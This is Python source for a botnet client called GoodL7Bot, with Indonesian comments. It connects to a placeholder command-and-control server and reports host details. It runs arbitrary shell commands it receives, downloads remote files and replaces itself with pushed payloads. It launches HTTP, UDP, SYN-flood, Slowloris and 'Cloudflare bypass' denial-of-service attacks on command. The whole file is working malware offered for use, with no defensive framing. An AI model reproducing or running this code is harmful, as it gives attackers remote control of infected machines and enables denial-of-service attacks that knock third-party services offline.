#!/usr/bin/env python3
import socket
import threading
import time
import json
import platform
import random
import sys
import os
import subprocess
import requests
import ssl
from urllib.parse import urlparse

# CONFIG - EDIT INI SESUAI C2 SERVER
SERVER_IP = "YOUR_C2_IP_HERE"  # Ganti dengan IP C2 server
SERVER_PORT = 4444             # Ganti dengan port C2 server
BOT_ID = None
VERSION = "2.0"

class GoodL7Bot:
    def __init__(self):
        self.running = True
        self.attacks = {}
        self.session = None
        self.bot_id = platform.node() + "_" + str(random.randint(1000, 9999))
        self.os_info = self.get_system_info()
        self.attack_power = self.calculate_power()
        
    def get_system_info(self):
        """Mendapatkan informasi sistem"""
        try:
            import psutil
            cpu_count = psutil.cpu_count()
            memory = psutil.virtual_memory().total / (1024**3)  # GB
            return {
                "os": platform.system(),
                "os_version": platform.version(),
                "arch": platform.machine(),
                "cpu_cores": cpu_count,
                "ram_gb": round(memory, 2),
                "hostname": platform.node(),
                "python_version": platform.python_version()
            }
        except:
            return {
                "os": platform.system(),
                "os_version": platform.version(),
                "arch": platform.machine(),
                "hostname": platform.node()
            }
    
    def calculate_power(self):
        """Menghitung power bot berdasarkan spesifikasi"""
        try:
            import psutil
            cpu_count = psutil.cpu_count()
            memory = psutil.virtual_memory().total / (1024**3)
            power = min(100, int((cpu_count * 10) + (memory * 5)))
            return power
        except:
            return 50
    
    def connect_to_c2(self):
        """Koneksi ke C2 server"""
        while self.running:
            try:
                print(f"[+] Connecting to C2: {SERVER_IP}:{SERVER_PORT}")
                self.session = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.session.settimeout(30)
                self.session.connect((SERVER_IP, SERVER_PORT))
                
                # Kirim info bot
                bot_info = {
                    "id": self.bot_id,
                    "os": self.os_info["os"],
                    "os_version": self.os_info["os_version"],
                    "arch": self.os_info["arch"],
                    "power": self.attack_power,
                    "version": VERSION,
                    "hostname": self.os_info["hostname"]
                }
                
                self.session.send(f"BOT_INFO:{json.dumps(bot_info)}".encode())
                print(f"[+] Connected to C2 as {self.bot_id}")
                
                # Main loop menerima perintah
                self.command_loop()
                
            except Exception as e:
                print(f"[-] Connection failed: {str(e)}")
                time.sleep(30)  # Tunggu 30 detik sebelum reconnect
    
    def command_loop(self):
        """Loop utama menerima perintah dari C2"""
        while self.running:
            try:
                data = self.session.recv(8192).decode().strip()
                if not data:
                    break
                
                if data.startswith("CMD:"):
                    command = data[4:]
                    self.execute_command(command)
                    
                elif data.startswith("ATTACK:"):
                    attack_data = json.loads(data[7:])
                    self.launch_attack(attack_data)
                    
                elif data == "PING":
                    self.session.send("PONG".encode())
                    
                elif data == "UPDATE":
                    self.update_payload()
                    
                elif data == "SYSINFO":
                    info = {
                        "id": self.bot_id,
                        "os": self.os_info["os"],
                        "power": self.attack_power,
                        "status": "active"
                    }
                    self.session.send(f"SYSINFO:{json.dumps(info)}".encode())
                
            except socket.timeout:
                self.session.send("ALIVE".encode())
            except Exception as e:
                print(f"[-] Command error: {str(e)}")
                break
    
    def execute_command(self, command):
        """Eksekusi shell command"""
        try:
            if command.startswith("!"):
                # Command khusus
                if command == "!kill":
                    self.running = False
                    os._exit(0)
                elif command == "!restart":
                    os.execl(sys.executable, sys.executable, *sys.argv)
                elif command.startswith("!download "):
                    url = command[10:]
                    self.download_file(url)
                    
            else:
                # Shell command biasa
                result = subprocess.check_output(
                    command, 
                    shell=True, 
                    stderr=subprocess.STDOUT,
                    timeout=10
                ).decode()
                self.session.send(f"CMD_RESULT:{result[:500]}".encode())
                
        except Exception as e:
            self.session.send(f"CMD_ERROR:{str(e)}".encode())
    
    def download_file(self, url):
        """Download file dari URL"""
        try:
            filename = url.split("/")[-1]
            response = requests.get(url, timeout=30)
            with open(filename, "wb") as f:
                f.write(response.content)
            self.session.send(f"DOWNLOADED:{filename}".encode())
        except Exception as e:
            self.session.send(f"DOWNLOAD_ERROR:{str(e)}".encode())
    
    def launch_attack(self, attack_data):
        """Launch attack berdasarkan perintah C2"""
        attack_id = attack_data.get("id", "unknown")
        method = attack_data.get("method", "HTTP-FLOOD")
        target = attack_data.get("target")
        port = attack_data.get("port", 80)
        duration = attack_data.get("duration", 60)
        threads = attack_data.get("threads", 10)
        
        print(f"[+] Starting attack {attack_id}: {method} -> {target}:{port}")
        
        # Kirim konfirmasi ke C2
        self.session.send(f"ATTACK_STARTED:{attack_id}".encode())
        
        # Start attack berdasarkan method
        attack_thread = threading.Thread(
            target=self.execute_attack,
            args=(attack_id, method, target, port, duration, threads)
        )
        attack_thread.daemon = True
        attack_thread.start()
        
        # Simpan attack info
        self.attacks[attack_id] = {
            "thread": attack_thread,
            "start_time": time.time(),
            "duration": duration
        }
    
    def execute_attack(self, attack_id, method, target, port, duration, threads):
        """Eksekusi attack sebenarnya"""
        end_time = time.time() + duration
        
        if method == "HTTP-FLOOD":
            self.http_flood(target, port, end_time, threads)
        elif method == "UDP-FLOOD":
            self.udp_flood(target, port, end_time, threads)
        elif method == "TCP-SYN":
            self.tcp_syn_flood(target, port, end_time, threads)
        elif method == "SLOWLORIS":
            self.slowloris(target, port, end_time, threads)
        elif method == "CF-BYPASS":
            self.cf_bypass(target, port, end_time, threads)
        
        # Kirim notifikasi attack selesai
        try:
            self.session.send(f"ATTACK_COMPLETED:{attack_id}".encode())
        except:
            pass
        
        # Hapus dari list attacks
        if attack_id in self.attacks:
            del self.attacks[attack_id]
    
    def http_flood(self, target, port, end_time, threads):
        """HTTP Flood attack"""
        from methods.http_flood import HTTPFlood
        attack = HTTPFlood(target, port, int(end_time - time.time()), threads)
        attack.start()
    
    def udp_flood(self, target, port, end_time, threads):
        """UDP Flood attack"""
        from methods.udp_flood import UDPFlood
        attack = UDPFlood(target, port, int(end_time - time.time()), threads)
        attack.start()
    
    def tcp_syn_flood(self, target, port, end_time, threads):
        """TCP SYN Flood"""
        from methods.tcp_syn import TCPSynFlood
        attack = TCPSynFlood(target, port, int(end_time - time.time()), threads)
        attack.start()
    
    def slowloris(self, target, port, end_time, threads):
        """Slowloris attack"""
        from methods.slowloris import Slowloris
        attack = Slowloris(target, port, int(end_time - time.time()), threads * 10)
        attack.start()
    
    def cf_bypass(self, target, port, end_time, threads):
        """Cloudflare bypass attack"""
        from methods.cloudflare_bypass import CloudflareBypass
        attack = CloudflareBypass(f"http://{target}", int(end_time - time.time()), threads)
        attack.start()
    
    def update_payload(self):
        """Update payload dari C2"""
        try:
            self.session.send("UPDATE_READY".encode())
            
            # Terima file baru
            with open("new_payload.py", "wb") as f:
                while True:
                    data = self.session.recv(4096)
                    if data == b"END_UPDATE":
                        break
                    f.write(data)
            
            # Ganti file lama
            os.replace("new_payload.py", sys.argv[0])
            self.session.send("UPDATE_COMPLETE".encode())
            
            # Restart
            os.execl(sys.executable, sys.executable, *sys.argv)
            
        except Exception as e:
            self.session.send(f"UPDATE_ERROR:{str(e)}".encode())
    
    def start(self):
        """Start bot"""
        # Hide process on Windows
        if platform.system() == "Windows":
            try:
                import ctypes
                ctypes.windll.kernel32.SetConsoleTitleW(f"GoodL7 Bot - {self.bot_id}")
            except:
                pass
        
        # Connect to C2
        connect_thread = threading.Thread(target=self.connect_to_c2)
        connect_thread.daemon = True
        connect_thread.start()
        
        # Keep alive
        while self.running:
            time.sleep(1)
            
            # Cek jika ada attack yang sudah selesai
            current_time = time.time()
            completed = []
            for attack_id, info in self.attacks.items():
                if current_time > info["start_time"] + info["duration"]:
                    completed.append(attack_id)
            
            for attack_id in completed:
                if attack_id in self.attacks:
                    del self.attacks[attack_id]

if __name__ == "__main__":
    # Check jika sudah running sebagai service
    if platform.system() == "Linux":
        import sys
        if "--service" not in sys.argv:
            # Run sebagai daemon
            import daemon
            with daemon.DaemonContext():
                bot = GoodL7Bot()
                bot.start()
        else:
            bot = GoodL7Bot()
            bot.start()
    else:
        bot = GoodL7Bot()
        bot.start()